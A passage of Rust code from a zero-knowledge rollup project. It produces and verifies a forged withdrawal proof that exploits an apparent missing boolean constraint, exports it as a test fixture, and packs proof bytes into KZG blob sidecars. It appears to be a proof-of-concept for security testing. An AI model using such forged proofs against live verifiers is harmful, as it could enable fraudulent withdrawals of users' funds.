    // Verify against the unmodified verifier data.
    withdrawal_vd
        .verify(forged_wd_proof.clone())
        .expect("unmodified withdrawal_vd.verify(forged_wd_proof)");
    let proven_pis: Vec<u32> = forged_wd_proof.public_inputs[0..8]
        .iter()
        .map(|x| x.0 as u32)
        .collect();
    assert_eq!(proven_pis.as_slice(), &target_pis_hash_u32);

    let wrapped = withdrawal_wrapper.prove(&forged_wd_proof)?;
    withdrawal_wrapper.data.verify(wrapped)?;
    let mut wd_pw = PartialWitness::new();
    wd_pw.set_proof_with_pis_target(&withdrawal_wrapper.wrap_proof, &forged_wd_proof)?;
    let forged_mle = prove_with_mle_v2::<F, C, D>(&withdrawal_wrapper.data, wd_pw)?;
    verify_mle_proof_v2(&withdrawal_wrapper.data, &withdrawal_vk, &forged_mle.proof)?;
    let json = export_mle_v2_json(&forged_mle.proof, &withdrawal_vk, &withdrawal_wrapper.data)?;
    validate_mle_v2_full_against_config_json(&json, &wrapper_config_json)?;

    fs::write(
        out_dir.join("forged_missing_boolean_withdrawal_mle.json"),
        &json,
    )?;
    write_lifecycle_kzg_sidecar(&out_dir)?;
    println!(
        "PASS: generated forged_withdrawal_mle_config.json, forged_missing_boolean_withdrawal_mle.json, and kzg_sidecar.json"
    );
    Ok(())
}

fn write_lifecycle_kzg_sidecar(out_dir: &Path) -> anyhow::Result<()> {
    use c_kzg::{Blob, BYTES_PER_BLOB};
    use sha2::{Digest as _, Sha256};

    const FIELD_ELEMENTS_PER_BLOB: usize = 4096;
    const PAYLOAD_BYTES_PER_FE: usize = 31;

    let raw_json = fs::read_to_string("contracts/test/data/lifecycle_validity_mle.json")?;
    let v: serde_json::Value = serde_json::from_str(&raw_json)?;
    let compact_hex = v["compactProof"]["bytes"]
        .as_str()
        .expect("missing compactProof.bytes");
    let payload = hex::decode(compact_hex.strip_prefix("0x").unwrap_or(compact_hex))?;

    let blob_count = (1 + payload.len().div_ceil(PAYLOAD_BYTES_PER_FE)).div_ceil(FIELD_ELEMENTS_PER_BLOB);
    let settings = intmax3_zkp::blob_sidecar::settings();
    let mut versioned_hashes = Vec::with_capacity(blob_count);
    let mut sidecars = Vec::with_capacity(blob_count * 96);

    for blob_idx in 0..blob_count {
        let mut raw = [0u8; BYTES_PER_BLOB];
        if blob_idx == 0 {
            raw[1..9].copy_from_slice(&(payload.len() as u64).to_be_bytes());
        }
        let local_start = if blob_idx == 0 { 1 } else { 0 };
        let global_base = blob_idx * FIELD_ELEMENTS_PER_BLOB;
        for local in local_start..FIELD_ELEMENTS_PER_BLOB {
            let src = (global_base + local - 1) * PAYLOAD_BYTES_PER_FE;
            if src >= payload.len() {
                break;
            }
            let take = (payload.len() - src).min(PAYLOAD_BYTES_PER_FE);
            raw[local * 32 + 1..local * 32 + 1 + take].copy_from_slice(&payload[src..src + take]);
        }
        let blob = Blob::from_bytes(&raw).expect("valid blob");
        let comm = settings.blob_to_kzg_commitment(&blob).expect("kzg commit").to_bytes();
        let proof = settings.compute_blob_kzg_proof(&blob, &comm).expect("kzg proof").to_bytes();
        assert!(settings.verify_blob_kzg_proof(&blob, &comm, &proof).expect("kzg verify"));
        let mut vh: [u8; 32] = Sha256::digest(comm.as_slice()).into();
        vh[0] = 0x01;
        versioned_hashes.push(format!("0x{}", hex::encode(vh)));
        sidecars.extend_from_slice(comm.as_slice());
        sidecars.extend_from_slice(proof.as_slice());
    }

    let out_json = serde_json::json!({
        "proof_length": payload.len(),
        "blob_count": blob_count,
        "versioned_hashes": versioned_hashes,
        "sidecars": format!("0x{}", hex::encode(&sidecars)),
    });
    fs::write(out_dir.join("kzg_sidecar.json"), serde_json::to_string_pretty(&out_json)?)?;
    Ok(())
}
